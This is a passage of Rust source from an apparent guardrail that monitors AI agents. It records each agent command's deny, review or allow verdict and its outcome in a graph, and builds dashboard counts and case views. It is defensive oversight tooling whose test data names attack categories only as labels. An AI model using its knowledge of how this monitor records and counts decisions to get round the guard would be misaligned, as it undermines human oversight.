        if context.outcome != DecisionOutcome::Unknown {
            attrs.insert("outcome".into(), context.outcome.as_str().to_string());
        }
        if let Some(recorded_at_ms) = context.recorded_at_ms {
            attrs.insert("recorded_at_ms".into(), recorded_at_ms.to_string());
        }
        // Which layer of the pipeline produced this verdict: the deterministic
        // rules (default), the session graph (chain escalation), the on-device
        // Warden model (ambiguous cases), an LLM, or a human. Community is
        // rules-only today; a verdict can carry `decided_by` to override once
        // Warden/LLM land.
        let decided_by = verdict
            .get("decided_by")
            .and_then(|d| d.as_str())
            .filter(|s| !s.is_empty())
            .unwrap_or("rules");
        attrs.insert("decided_by".into(), decided_by.to_string());
        if let Some(r) = verdict.get("risk_score").and_then(|r| r.as_i64()) {
            attrs.insert("risk".into(), r.to_string());
        }
        // The human reason, kept (trimmed) so the dashboard can show WHY a command
        // was flagged in its drill-down without re-running the engine.
        if let Some(why) = verdict.get("explanation").and_then(|e| e.as_str()) {
            let why = why.trim();
            if !why.is_empty() {
                attrs.insert("explanation".into(), short(why, 300));
            }
        }
        // What the verdict's rules map to (a label, never a reason): the ATLAS
        // techniques and the NIST AI RMF subcategories, each a comma list.
        if let Some(frameworks) = verdict.get("frameworks") {
            let list = |key: &str, field: Option<&str>| -> String {
                frameworks
                    .get(key)
                    .and_then(|v| v.as_array())
                    .map(|items| {
                        items
                            .iter()
                            .filter_map(|item| match field {
                                Some(field) => item.get(field).and_then(|v| v.as_str()),
                                None => item.as_str(),
                            })
                            .collect::<Vec<_>>()
                            .join(",")
                    })
                    .unwrap_or_default()
            };
            for (attr, key, field) in [
                ("atlas", "atlas", Some("id")),
                ("nist_ai_rmf", "nist_ai_rmf", None),
            ] {
                let joined = list(key, field);
                if !joined.is_empty() {
                    attrs.insert(attr.into(), short(&joined, 300));
                }
            }
        }
        // A refused or reviewed command is kept whole beside the short label:
        // the label is for the screen, this is for the person who reviews the
        // decision and for tuning rules. Only when the label had to be cut, so
        // a short command is not stored twice. Allowed commands keep only the
        // label: they are the bulk of the record and nobody reviews them.
        // For an MCP call `command` is the router's tool summary, already cut
        // at 240 characters, so that summary is all "whole" means there.
        let label = short(command, 120);
        if matches!(rec.as_str(), "deny" | "review") && label != command.trim() {
            attrs.insert(
                "command_full".into(),
                bounded_full(command, MAX_FULL_COMMAND_CHARS),
            );
        }
        origin.write_attrs(&mut attrs);
        self.upsert_node(Node {
            id: cmd_id.clone(),
            kind: "command".into(),
            label,
            attrs,
        });
        self.add_edge(&session_id, &cmd_id, "ran");

        // ATR categories the command matched.
        if let Some(matches) = verdict.get("atr_matches").and_then(|m| m.as_array()) {
            for m in matches {
                if let Some(cat) = m.get("category").and_then(|c| c.as_str()) {
                    let cat_id = format!("cat:{cat}");
                    self.upsert_node(Node {
                        id: cat_id.clone(),
                        kind: "category".into(),
                        label: cat.to_string(),
                        attrs: BTreeMap::new(),
                    });
                    self.add_edge(&cmd_id, &cat_id, "triggered");
                }
            }
        }

        // OWASP Agentic (ASI) ids the verdict flagged.
        if let Some(ids) = verdict.get("asi_ids").and_then(|a| a.as_array()) {
            for id in ids {
                if let Some(asi) = id.as_str() {
                    let asi_id = format!("asi:{asi}");
                    self.upsert_node(Node {
                        id: asi_id.clone(),
                        kind: "asi".into(),
                        label: asi.to_string(),
                        attrs: BTreeMap::new(),
                    });
                    self.add_edge(&cmd_id, &asi_id, "flags");
                }
            }
        }

        // Sequence edge from the previous command in this session.
        if seq > 0 {
            let prev = format!("cmd:{session}:{}", seq - 1);
            if self.nodes.iter().any(|n| n.id == prev) {
                self.add_edge(&prev, &cmd_id, "next");
            }
        }
    }

    /// The next command index for `session`: one past the HIGHEST index it has.
    ///
    /// Deliberately not a count. Ids are `cmd:<session>:<seq>` and `upsert_node`
    /// mutates a node with an existing id in place, so the moment anything
    /// removes an old command, a count-derived index points back at an id that
    /// is still in use and the next command OVERWRITES a surviving one instead
    /// of appending. Pruning does exactly that, so counting was a data-loss bug
    /// waiting on a large enough graph.
    pub fn next_seq(&self, session: &str) -> usize {
        let prefix = format!("cmd:{session}:");
        self.nodes
            .iter()
            .filter(|n| n.kind == "command")
            .filter_map(|n| n.id.strip_prefix(&prefix))
            .filter_map(|seq| seq.parse::<usize>().ok())
            .max()
            .map_or(0, |highest| highest + 1)
    }

    /// Counts for a quick summary / dashboard.
    ///
    /// `sessions` counts the sessions that RECORDED SOMETHING, not the session
    /// nodes in the file. The two are not the same, and the difference was
    /// visible on a live dashboard: the Overview tile said 4 sessions beside a
    /// Posture panel listing 3 session ids.
    ///
    /// Two classes of session node hold no commands. `session:host` is a
    /// container the paid agent creates for host observations when the
    /// guardrail never ran here (`graph_complement`), and every surface on that
    /// side already skips it because it is not an agent session. And a prune
    /// keeps session anchors forever while dropping old commands, so a session
    /// can outlive everything it ran. Counting either as a session inflates the
    /// denominator of a tile whose numerator is decisions.
    ///
    /// The session of a command is taken from BOTH the `ran` edge and the
    /// command's own id (`cmd:<session>:<seq>`), because a prune that predates
    /// the anchor fix stranded commands whose edge is gone. Names collected
    /// from either side are bare (no `session:` prefix), so the two agree.
    pub fn stats(&self) -> GraphStats {
        let mut s = GraphStats::default();
        // COUNT THE SESSION NODES.
        //
        // This used to union three derivations: `ran` edges, and a session name
        // parsed out of each command id. The parse is where it went wrong. On
        // the measured host the graph held four session nodes
        // (`mcp:innerwarden` and three `wren-*`), the edges agreed, and the
        // command-id parse produced SIX, inventing `local` and `mcp` by
        // splitting `cmd:mcp:innerwarden:...` at the wrong colon and counting a
        // fragment as a session. The screen then said "across 6 sessions" beside
        // a page listing three, and the gap grew as the host ran.
        //
        // A session node is the record's own answer to how many sessions there
        // are. The derivations stay as a FALLBACK for a graph written before
        // session nodes existed, where they are the only answer available.
        // A session node that RAN something.
        //
        // Two wrong answers were live at once. Counting the `ran` edges alone
        // was right about which sessions exist but the union below added a name
        // parsed out of every command id, and on the measured host that split
        // `cmd:mcp:innerwarden:...` at the wrong colon and invented `mcp` and
        // `local`, so the screen said six over a page listing three. Counting
        // session NODES alone is also wrong: `session:host` is a container the
        // paid agent writes when the guardrail never ran here, it holds no
        // commands, and no other surface treats it as a session anybody worked
        // in.
        //
        // The intersection is the answer to the question the screen asks. A
        // `ran` edge is the record saying this session did something.
        let mut sessions: std::collections::BTreeSet<&str> = std::collections::BTreeSet::new();
        for e in &self.edges {
            if e.kind == "ran" {
                sessions.insert(e.from.strip_prefix("session:").unwrap_or(e.from.as_str()));
            }
        }
        let from_edges = !sessions.is_empty();
        for n in &self.nodes {
            if n.kind == "command" {
                s.commands += 1;
                // Only when the graph carries no `ran` edges at all, which is a
                // record written before they existed. Never beside them: the
                // parse is where the invented names came from.
                if !from_edges {
                    if let Some(session) = command_session(&n.id) {
                        sessions.insert(session);
                    }
                }
                match n.attrs.get("recommendation").map(String::as_str) {
                    Some("deny") => {
                        s.blocked += 1; // backwards-compatible alias
                        s.deny_verdicts += 1;
                    }
                    Some("review") => {
                        s.review += 1; // backwards-compatible alias
                        s.review_verdicts += 1;
                    }
                    Some("allow") => s.allow_verdicts += 1,
                    _ => s.unknown_verdicts += 1,
                }
                let outcome = n.attrs.get("outcome").map(String::as_str);
                match outcome {
                    Some("blocked") => s.actual_blocks += 1,
                    Some("would_block") => s.would_block += 1,
                    Some("screened") => s.screened += 1,
                    Some("allowed") => {}
                    _ => s.outcomes_unknown += 1,
                }
                // The CROSS of the two, because the marginals cannot answer the
                // one question the headline asks.
                //
                // `deny_verdicts` partitions by RECOMMENDATION and
                // `actual_blocks` by OUTCOME, so "how many denies were not
                // blocked" is not `deny_verdicts - actual_blocks`, and it is not
                // that minus `screened` either: on the measured host `screened`
                // (16) included the six allows, so subtracting it explained away
                // ten real denies and the page went back to saying everything
                // was fine. Two axes, one join, counted here where both
                // attributes are on the same node.
                if n.attrs.get("recommendation").map(String::as_str) == Some("deny")
                    && outcome != Some("blocked")
                {
                    s.denies_without_block += 1;
                }
            }
        }
        s.sessions = sessions.len();
        s
    }

    /// A human narrative of the graph, grouped by session, in ingest order. This
    /// is Community's headline output: what the AI agent did and what the
    /// guardrail made of it.
    pub fn narrate(&self) -> String {
        let sessions: Vec<&Node> = self.nodes.iter().filter(|n| n.kind == "session").collect();
        if sessions.is_empty() {
            return "No agent activity recorded yet.".into();
        }
        let mut out = String::new();
        for sess in sessions {
            let sid = &sess.id;
            // command nodes reachable from this session by a "ran" edge, in seq order.
            let mut cmds: Vec<&Node> = self
                .edges
                .iter()
                .filter(|e| &e.from == sid && e.kind == "ran")
                .filter_map(|e| self.nodes.iter().find(|n| n.id == e.to))
                .collect();
            cmds.sort_by_key(|n| {
                n.attrs
                    .get("seq")
                    .and_then(|s| s.parse::<usize>().ok())
                    .unwrap_or(0)
            });
            let deny_verdicts = cmds
                .iter()
                .filter(|c| c.attrs.get("recommendation").map(String::as_str) == Some("deny"))
                .count();
            out.push_str(&format!(
                "Session {}, {} command(s), {} deny verdict(s):\n",
                sess.label,
                cmds.len(),
                deny_verdicts
            ));
            for c in &cmds {
                let rec = c
                    .attrs
                    .get("recommendation")
                    .map(String::as_str)
                    .unwrap_or("unknown");
                let outcome = c
                    .attrs
                    .get("outcome")
                    .map(String::as_str)
                    .unwrap_or("unknown");
                let icon = match outcome {
                    "blocked" => "🚫",
                    "would_block" => "◇",
                    "screened" => "•",
                    "allowed" => "✓",
                    _ if rec == "deny" => "!",
                    _ if rec == "review" => "⚠️",
                    _ if rec == "allow" => "✓",
                    _ => "?",
                };
                let cats: Vec<&str> = self
                    .edges
                    .iter()
                    .filter(|e| e.from == c.id && e.kind == "triggered")
                    .filter_map(|e| self.nodes.iter().find(|n| n.id == e.to))
                    .map(|n| n.label.as_str())
                    .collect();
                let tail = if cats.is_empty() {
                    String::new()
                } else {
                    format!("  [{}]", cats.join(", "))
                };
                out.push_str(&format!(
                    "  {icon} {}, {rec} (outcome: {outcome}){tail}\n",
                    c.label
                ));
            }
        }
        out.trim_end().to_string()
    }

    /// The Home-screen summary: verdict counts, actual outcomes, the top ATR
    /// categories seen, and recent decisions. The legacy `blocked` /
    /// `recent_blocks` fields remain as deny-verdict aliases for old clients.
    /// A read index built ONCE over the graph so per-command / per-session lookups
    /// are O(degree) instead of scanning every node/edge. Without it the polled
    /// `overview` / `cases_page` are O(edges × nodes) and degrade as the graph grows.
    fn index(&self) -> Index<'_> {
        let mut by_id = std::collections::HashMap::with_capacity(self.nodes.len());
        for n in &self.nodes {
            by_id.insert(n.id.as_str(), n);
        }
        let mut out: std::collections::HashMap<&str, Vec<&Edge>> = std::collections::HashMap::new();
        let mut inn: std::collections::HashMap<&str, Vec<&Edge>> = std::collections::HashMap::new();
        for e in &self.edges {
            out.entry(e.from.as_str()).or_default().push(e);
            inn.entry(e.to.as_str()).or_default().push(e);
        }
        Index { by_id, out, inn }
    }

    fn decision_summary(&self, n: &Node, ix: &Index<'_>) -> DecisionSummary {
        let session = ix
            .inn
            .get(n.id.as_str())
            .into_iter()
            .flatten()
            .find(|e| e.kind == "ran")
            .map(|e| {
                e.from
                    .strip_prefix("session:")
                    .unwrap_or(&e.from)
                    .to_string()
            })
            .unwrap_or_default();
        let categories = ix
            .out
            .get(n.id.as_str())
            .into_iter()
            .flatten()
            .filter(|e| e.kind == "triggered")
            .filter_map(|e| ix.by_id.get(e.to.as_str()))
            .map(|nn| nn.label.clone())
            .collect();
        DecisionSummary {
            id: n.id.clone(),
            session,
            command: n.label.clone(),
            recommendation: n
                .attrs
                .get("recommendation")
                .cloned()
                .unwrap_or_else(|| "unknown".into()),
            outcome: n
                .attrs
                .get("outcome")
                .cloned()
                .unwrap_or_else(|| "unknown".into()),
            mode_at_decision: n
                .attrs
                .get("mode_at_decision")
                .cloned()
                .unwrap_or_else(|| "unknown".into()),
            recorded_at_ms: n
                .attrs
                .get("recorded_at_ms")
                .and_then(|s| s.parse::<u64>().ok()),
            categories,
            decided_by: n
                .attrs
                .get("decided_by")
                .cloned()
                .unwrap_or_else(|| "unknown".into()),
        }
    }

    pub fn overview(&self, recent_limit: usize) -> Overview {
        let stats = self.stats();
        let ix = self.index();

        // How often each ATR category was triggered, across all commands.
        //
        // THE UNIT, because a dashboard read it as a census of decisions and
        // reported the gap as lost signal: this counts `triggered` EDGES, one
        // per (command, category) pair, so one decision can add several and a
        // decision whose rule carries no category adds none at all. Every
        // built-in MCP rule is in that second group today (`VerdictAlert::
        // builtin` sets `category: None`, so `graph_io::verdict_json` writes no
        // `atr_matches` for it), and OWASP ids hang off `flags` edges to `asi`
        // nodes, which are filtered out here on purpose.
        //
        // So this total neither is, nor can be made into, the deny count beside
        // it on the Overview. Do not "fix" the difference by counting decisions
        // here: the honest repair is the card saying which unit it prints, and
        // giving the built-in rules real categories if the signal is wanted.
        let mut cat_counts: BTreeMap<String, usize> = BTreeMap::new();
        for e in &self.edges {
            if e.kind == "triggered" {
                if let Some(cat) = ix.by_id.get(e.to.as_str()).filter(|n| n.kind == "category") {
                    *cat_counts.entry(cat.label.clone()).or_insert(0) += 1;
                }
            }
        }
        let mut top: Vec<(String, usize)> = cat_counts.into_iter().collect();
        top.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
        let top_categories = top
            .into_iter()
            .take(8)
            .map(|(name, count)| CategoryCount { name, count })
            .collect();

        // Compatibility list: these are deny recommendations, not necessarily
        // commands that were blocked. New clients use `recent_decisions`.
        let blocks: Vec<BlockSummary> = self
            .nodes
            .iter()
            .rev()
            .filter(|n| {
                n.kind == "command"
                    && n.attrs.get("recommendation").map(String::as_str) == Some("deny")
            })
            .take(recent_limit)
            .map(|n| self.decision_summary(n, &ix))
            .collect();

        let recent_decisions: Vec<DecisionSummary> = self
            .nodes
            .iter()
            .rev()
            .filter(|n| n.kind == "command")
            .take(recent_limit)
            .map(|n| self.decision_summary(n, &ix))
            .collect();

        Overview {
            sessions: stats.sessions,
            commands: stats.commands,
            blocked: stats.blocked,
            review: stats.review,
            allowed: stats.allow_verdicts,
            deny_verdicts: stats.deny_verdicts,
            review_verdicts: stats.review_verdicts,
            allow_verdicts: stats.allow_verdicts,
            unknown_verdicts: stats.unknown_verdicts,
            actual_blocks: stats.actual_blocks,
            would_block: stats.would_block,
            screened: stats.screened,
            outcomes_unknown: stats.outcomes_unknown,
            denies_without_block: stats.denies_without_block,
            top_categories,
            recent_blocks: blocks,
            recent_decisions,
        }
    }

    /// Build the full drill-down view of one command node: its verdict, risk,
    /// decided_by, the ATR categories + OWASP-Agentic ids it triggered, and the
    /// human explanation. The linked category/asi labels are read from the graph.
    fn cmd_view(&self, n: &Node, recommendation: String, ix: &Index) -> CmdView {
        let linked = |kind: &'static str| -> Vec<String> {
            ix.out
                .get(n.id.as_str())
                .into_iter()
                .flatten()
                .filter(|e| e.kind == "triggered" || e.kind == "flags")
                .filter_map(|e| ix.by_id.get(e.to.as_str()).filter(|nn| nn.kind == kind))
                .map(|nn| nn.label.clone())
                .collect()
        };
        CmdView {
            id: n.id.clone(),
            seq: n
                .attrs
                .get("seq")
                .and_then(|s| s.parse::<usize>().ok())
                .unwrap_or(0),
            command: n.label.clone(),
            recommendation,
            outcome: n
                .attrs
                .get("outcome")
                .cloned()
                .unwrap_or_else(|| "unknown".into()),
            mode_at_decision: n
                .attrs
                .get("mode_at_decision")
                .cloned()
                .unwrap_or_else(|| "unknown".into()),
            recorded_at_ms: n
                .attrs
                .get("recorded_at_ms")
                .and_then(|s| s.parse::<u64>().ok()),
            risk: n.attrs.get("risk").and_then(|r| r.parse::<i64>().ok()),
            decided_by: n
                .attrs
                .get("decided_by")
                .cloned()
                .unwrap_or_else(|| "unknown".into()),
            categories: linked("category"),
            asi: linked("asi"),
            explanation: n.attrs.get("explanation").cloned().unwrap_or_default(),
        }
    }

    /// A filtered, paginated view of the sessions for the dashboard's Cases screen.
    /// Sessions come newest-first. `session` narrows to one (by label or id);
    /// `verdict` (deny|review|allow) and `query` (command substring, case-
    /// insensitive) filter the commands and drop sessions with no match. Pagination
    /// (`offset`/`limit`) is over the MATCHING sessions, so the browser never loads
    /// the whole graph. Per-session commands are capped (with `truncated`) to bound
    /// the payload. Pure/tested.
    pub fn cases_page(
        &self,
        session: Option<&str>,
        verdict: Option<&str>,
        query: Option<&str>,
        offset: usize,
        limit: usize,
    ) -> CasesPage {
        const MAX_ITEMS: usize = 500;
        let q = query
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_lowercase);
        let verdict = verdict.filter(|v| matches!(*v, "deny" | "review" | "allow" | "unknown"));
        let has_cmd_filter = verdict.is_some() || q.is_some();
        let ix = self.index();

        let node_positions: HashMap<&str, usize> = self
            .nodes
            .iter()
            .enumerate()
            .map(|(index, node)| (node.id.as_str(), index))
            .collect();
        let latest_command_position = |session: &Node| {
            ix.out
                .get(session.id.as_str())
                .into_iter()
                .flatten()
                .filter(|edge| edge.kind == "ran")
                .filter_map(|edge| node_positions.get(edge.to.as_str()).copied())
                .max()
                .unwrap_or_else(|| {
                    node_positions
                        .get(session.id.as_str())
                        .copied()
                        .unwrap_or(0)
                })
        };
        let mut sessions: Vec<&Node> = self.nodes.iter().filter(|n| n.kind == "session").collect();
        // Sessions whose anchor node was pruned and never recreated.
        //
        // `drop_oldest` no longer removes anchors, but stores written before
        // that fix still hold commands whose session node is simply gone: on
        // the operator's machine, 150 commands across two finished sessions
        // that never ran again to recreate theirs. Without this they are
        // counted by the Overview and reachable from no list at all, which is
        // the same invisibility the id fallback below was written to end.
        //
        // Rebuilt from the command ids, which carry the session, so a recovered
        // session behaves exactly like a live one.
        let anchored: std::collections::HashSet<&str> = sessions
            .iter()
            .map(|s| s.id.strip_prefix("session:").unwrap_or(&s.id))
            .collect();
        let mut recovered: Vec<Node> = Vec::new();
        let mut seen_recovered: std::collections::HashSet<String> =
            std::collections::HashSet::new();
        for node in &self.nodes {
            if node.kind != "command" {
                continue;
            }
            let Some(rest) = node.id.strip_prefix("cmd:") else {
                continue;
            };
            let Some((session_key, _)) = rest.rsplit_once(':') else {
                continue;
            };
            if anchored.contains(session_key) || !seen_recovered.insert(session_key.to_string()) {
                continue;
            }
            recovered.push(Node {
                id: format!("session:{session_key}"),
                kind: "session".into(),
                label: session_key.to_string(),
                attrs: BTreeMap::new(),
            });
        }
        sessions.extend(recovered.iter());
        sessions.sort_by_key(|session| std::cmp::Reverse(latest_command_position(session)));

        // A matching session, LIGHTWEIGHT: totals + the matched command node refs,
        // but NOT the heavy `cmd_view` (categories/asi/explanation). The `cmd_view`
        // is materialized in pass 2 only for the sessions on the requested page, so a
        // deep offset doesn't build detail for every session in the graph.
        struct Kept<'a> {
            s: &'a Node,
            total: usize,
            blocked: usize,
            review: usize,
            allowed: usize,
            unknown_verdicts: usize,
            actual_blocks: usize,
            would_block: usize,
            screened: usize,
            outcomes_unknown: usize,
            matched: Vec<&'a Node>,
            matched_count: usize,
        }
        let mut kept: Vec<Kept> = Vec::new();
        let mut total_commands = 0usize;
        for s in sessions {
            if let Some(sf) = session {
                let short_id = s.id.strip_prefix("session:").unwrap_or(&s.id);
                if sf != s.label && sf != short_id && sf != s.id {
                    continue;
                }
            }
            // Commands reached by the `ran` edge, PLUS any whose id names this
            // session and whose edge is gone.
            //
            // The id is `cmd:{session}:{seq}` (see `ingest_verdict`), so the
            // link is recoverable from the node itself and needs no extra edge
            // and no extra bytes in the store. That matters because a prune
            // used to drop the session anchor and take every `ran` edge with
            // it: on the operator's own machine 13,748 of 15,632 commands, 88%
            // of the record, were unreachable from this list while the Overview
            // happily counted all of them. `drop_oldest` no longer drops
            // anchors, but that only protects material recorded from now on;
            // this recovers what was already stranded.
            let session_key = s.id.strip_prefix("session:").unwrap_or(&s.id);
            let prefix = format!("cmd:{session_key}:");
            let mut seen: std::collections::HashSet<&str> = std::collections::HashSet::new();
            let mut cmds: Vec<&Node> = ix
                .out
                .get(s.id.as_str())
                .into_iter()
                .flatten()
                .filter(|e| e.kind == "ran")
                .filter_map(|e| ix.by_id.get(e.to.as_str()).copied())
                .inspect(|n| {
                    seen.insert(n.id.as_str());
                })
                .collect();
            cmds.extend(
                self.nodes
                    .iter()
                    .filter(|n| n.kind == "command")
                    .filter(|n| n.id.starts_with(prefix.as_str()))
                    .filter(|n| !seen.contains(n.id.as_str())),
            );
            // A session that ran nothing is not a session anybody worked in.
            //
            // MEASURED in the third dashboard audit: the Overview tile said
            // four sessions and this list showed three. The tile counts the
            // sessions that hold a `ran` edge, on the reasoning that
            // `session:host` is a container the paid agent writes when the
            // guardrail never ran here and holds no commands. This list counted
            // session NODES, so it kept that container, counted it, and then
            // had nothing to draw for it. Two screens answering the same
            // question with different rules is a difference the reader has to
            // explain, and the only explanation available to them is data loss.
            //
            // The same rule, applied here: no commands, not a session. That
            // also removes an empty row from the list, which is what the
            // fourth session would have rendered as.
            if cmds.is_empty() {
                continue;
            }
            cmds.sort_by_key(|n| {
                std::cmp::Reverse(
                    n.attrs
                        .get("seq")
                        .and_then(|x| x.parse::<usize>().ok())
                        .unwrap_or(0),
                )
            });

            let (mut blocked, mut review, mut allowed, mut unknown_verdicts) =
                (0usize, 0usize, 0usize, 0usize);
            let (mut actual_blocks, mut would_block, mut screened, mut outcomes_unknown) =
                (0usize, 0usize, 0usize, 0usize);
            let mut matched: Vec<&Node> = Vec::new();
            let mut matched_count = 0usize;
            for n in &cmds {
                let rec = n
                    .attrs
                    .get("recommendation")
                    .map(String::as_str)
                    .unwrap_or("unknown");
                match rec {
                    "deny" => blocked += 1,
                    "review" => review += 1,
                    "allow" => allowed += 1,
                    _ => unknown_verdicts += 1,
                }
                match n.attrs.get("outcome").map(String::as_str) {
                    Some("blocked") => actual_blocks += 1,
                    Some("would_block") => would_block += 1,
                    Some("screened") => screened += 1,
                    Some("allowed") => {}
                    _ => outcomes_unknown += 1,
                }
                if let Some(vf) = verdict {
                    if rec != vf {
                        continue;
                    }
                }
                if let Some(ref qq) = q {
                    if !n.label.to_lowercase().contains(qq) {
                        continue;
                    }
                }
                matched_count += 1;
                if matched.len() < MAX_ITEMS {
                    matched.push(n);
                }
            }

            if has_cmd_filter && matched_count == 0 {
                continue; // nothing in this session matches the command filter
            }
            total_commands += if has_cmd_filter {
                matched_count
            } else {
                cmds.len()
            };
            kept.push(Kept {
                s,
                total: cmds.len(),
                blocked,
                review,
                allowed,
                unknown_verdicts,
                actual_blocks,
                would_block,
                screened,
                outcomes_unknown,
                matched,
                matched_count,
            });
        }

        let total_sessions = kept.len();
        // Pass 2: build the heavy drill-down only for the visible page.
        let views: Vec<SessionView> = kept
            .into_iter()
            .skip(offset)
            .take(limit)
            .map(|k| {
                let items: Vec<CmdView> = k
                    .matched
                    .iter()
                    .map(|n| {
                        let rec = n
                            .attrs
                            .get("recommendation")
                            .cloned()
                            .unwrap_or_else(|| "unknown".into());
                        self.cmd_view(n, rec, &ix)
                    })
                    .collect();
                SessionView {
                    id: k.s.id.clone(),
                    label: k.s.label.clone(),
                    commands: k.total,
                    blocked: k.blocked,
                    review: k.review,
                    allowed: k.allowed,
                    deny_verdicts: k.blocked,
                    review_verdicts: k.review,
                    allow_verdicts: k.allowed,
                    unknown_verdicts: k.unknown_verdicts,
                    actual_blocks: k.actual_blocks,
                    would_block: k.would_block,
                    screened: k.screened,
                    outcomes_unknown: k.outcomes_unknown,
                    truncated: k.matched_count > items.len(),
                    items,
                }
            })
            .collect();

        CasesPage {
            sessions: views,
            total_sessions,
            total_commands,
            offset,
            limit,
        }
    }
}

/// Node counts for a quick summary.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct GraphStats {
    /// Sessions that recorded at least one command, for the whole life of the
    /// file. NOT the number of session nodes: a container with no commands
    /// (`session:host`, or an anchor whose commands were pruned) is not a
    /// session anybody ran anything in. See [`Graph::stats`].
    pub sessions: usize,
    /// Every command node in the file, for the whole life of the file. There is
    /// no time window here: a screen that prints this beside a windowed figure
    /// has to say which is which.
    pub commands: usize,
    /// Backwards-compatible alias for `deny_verdicts`; not proof of enforcement.
    pub blocked: usize,
    /// Backwards-compatible alias for `review_verdicts`.
    pub review: usize,
    pub deny_verdicts: usize,
    pub review_verdicts: usize,
    pub allow_verdicts: usize,
    pub unknown_verdicts: usize,
    pub actual_blocks: usize,
    pub would_block: usize,
    pub screened: usize,
    pub outcomes_unknown: usize,
    /// Commands the guardrail said DENY on whose outcome was not a block.
    ///
    /// A cross of two partitions that the marginals beside it cannot express:
    /// `deny_verdicts` counts recommendations, `actual_blocks` counts outcomes,
    /// and `screened` counts outcomes for allows as well as denies. Anyone
    /// deriving this by subtraction gets it wrong, which is why it is counted
    /// where both attributes sit on one node.
    ///
    /// Most of these are a one-off `check-command`: the guard was asked, it
    /// answered deny, and there was no execution to stop. That is the product
    /// working, not failing, so a screen must not read this as a breach. What
    /// nobody here can know is whether the caller honoured the answer.
    pub denies_without_block: usize,
}

/// The Home-screen summary (JSON-serialized by the dashboard API).
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
pub struct Overview {
    /// Sessions that recorded at least one command, all time. Mirrors
    /// [`GraphStats::sessions`]; a reader that lists session ids from a
    /// narrower rule (the paid Posture panel drops MCP sessions) will print a
    /// smaller number and must say what it excludes.
    pub sessions: usize,
    /// Recorded decisions, all time, ungrouped. The Cases screen counts CASES
    /// inside a window, so the two figures are different units over different
    /// spans and neither may be presented as a check on the other.
    pub commands: usize,
    /// Legacy deny-verdict alias retained for old dashboard bundles.
    pub blocked: usize,
    /// Legacy review-verdict alias retained for old dashboard bundles.
    pub review: usize,
    /// Legacy allow-verdict alias retained for old dashboard bundles.
    pub allowed: usize,
    pub deny_verdicts: usize,
    pub review_verdicts: usize,
    pub allow_verdicts: usize,
    pub unknown_verdicts: usize,
    pub actual_blocks: usize,
    pub would_block: usize,
    pub screened: usize,
    pub outcomes_unknown: usize,
    /// Commands the guardrail said DENY on whose outcome was not a block.
    ///
    /// A cross of two partitions that the marginals beside it cannot express:
    /// `deny_verdicts` counts recommendations, `actual_blocks` counts outcomes,
    /// and `screened` counts outcomes for allows as well as denies. Anyone
    /// deriving this by subtraction gets it wrong, which is why it is counted
    /// where both attributes sit on one node.
    ///
    /// Most of these are a one-off `check-command`: the guard was asked, it
    /// answered deny, and there was no execution to stop. That is the product
    /// working, not failing, so a screen must not read this as a breach. What
    /// nobody here can know is whether the caller honoured the answer.
    pub denies_without_block: usize,
    pub top_categories: Vec<CategoryCount>,
    /// Legacy list of deny verdicts; entries now include their actual outcome.
    pub recent_blocks: Vec<BlockSummary>,
    pub recent_decisions: Vec<DecisionSummary>,
}

/// An ATR category and how many commands triggered it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct CategoryCount {
    pub name: String,
    pub count: usize,
}

/// A recent command decision. `id` is the persisted command node's stable id.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DecisionSummary {
    pub id: String,
    pub session: String,
    pub command: String,
    pub recommendation: String,
    pub outcome: String,
    pub mode_at_decision: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub recorded_at_ms: Option<u64>,
    pub categories: Vec<String>,
    /// Which pipeline layer decided this ("rules" | "graph" | "warden" | ...).
    pub decided_by: String,
}

/// Backwards-compatible Rust name for the legacy `recent_blocks` collection.
pub type BlockSummary = DecisionSummary;

/// One command's full drill-down detail for the Cases screen.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct CmdView {
    pub id: String,
    pub seq: usize,
    pub command: String,
    pub recommendation: String,
    pub outcome: String,
    pub mode_at_decision: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub recorded_at_ms: Option<u64>,
    pub risk: Option<i64>,
    pub decided_by: String,
    pub categories: Vec<String>,
    pub asi: Vec<String>,
    pub explanation: String,
}

/// One session (an agent run) with its command list, for the Cases screen.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct SessionView {
    pub id: String,
    pub label: String,
    /// Totals across the WHOLE session (not just the filtered `items`).
    pub commands: usize,
    /// Legacy deny-verdict alias retained for old dashboard bundles.
    pub blocked: usize,
    pub review: usize,
    pub allowed: usize,
    pub deny_verdicts: usize,
    pub review_verdicts: usize,
    pub allow_verdicts: usize,
    pub unknown_verdicts: usize,
    pub actual_blocks: usize,
    pub would_block: usize,
    pub screened: usize,
    pub outcomes_unknown: usize,
    /// The commands shown (all, or only those matching an active filter), capped.
    pub items: Vec<CmdView>,
    /// True when the session had more matching commands than `items` carries.
    pub truncated: bool,
}

/// A filtered, paginated page of sessions for the Cases screen.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct CasesPage {
    pub sessions: Vec<SessionView>,
    /// Sessions matching the filter (before pagination).
    pub total_sessions: usize,
    /// Commands matching the filter across all matching sessions.
    pub total_commands: usize,
    pub offset: usize,
    pub limit: usize,
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn deny() -> Value {
        json!({
            "recommendation": "deny",
            "risk_score": 240,
            "atr_matches": [
                {"category": "privilege-escalation"},
                {"category": "tool-poisoning"}
            ],
            "asi_ids": ["ASI02", "ASI05"]
        })
    }

    /// A verdict's frameworks block is kept on its node as the ATLAS ids and
    /// the NIST AI RMF subcategories, each a comma list; a verdict with no
    /// block keeps neither. FAILS ON REVERT of the `frameworks` read in
    /// `ingest_verdict_with_origin`.
    #[test]
    fn a_verdicts_frameworks_are_kept_on_its_node() {
        let mut g = Graph::new();
        let mut verdict = deny();
        verdict["frameworks"] = json!({
            "atlas": [{"id": "AML.T0051.001", "name": "LLM Prompt Injection: Indirect"},
                      {"id": "AML.T0053", "name": "AI Agent Tool Invocation"}],
            "nist_ai_rmf": ["MAP 3.4", "MEASURE 2.7"],
        });
        g.ingest_verdict("s", 0, "call", &verdict);
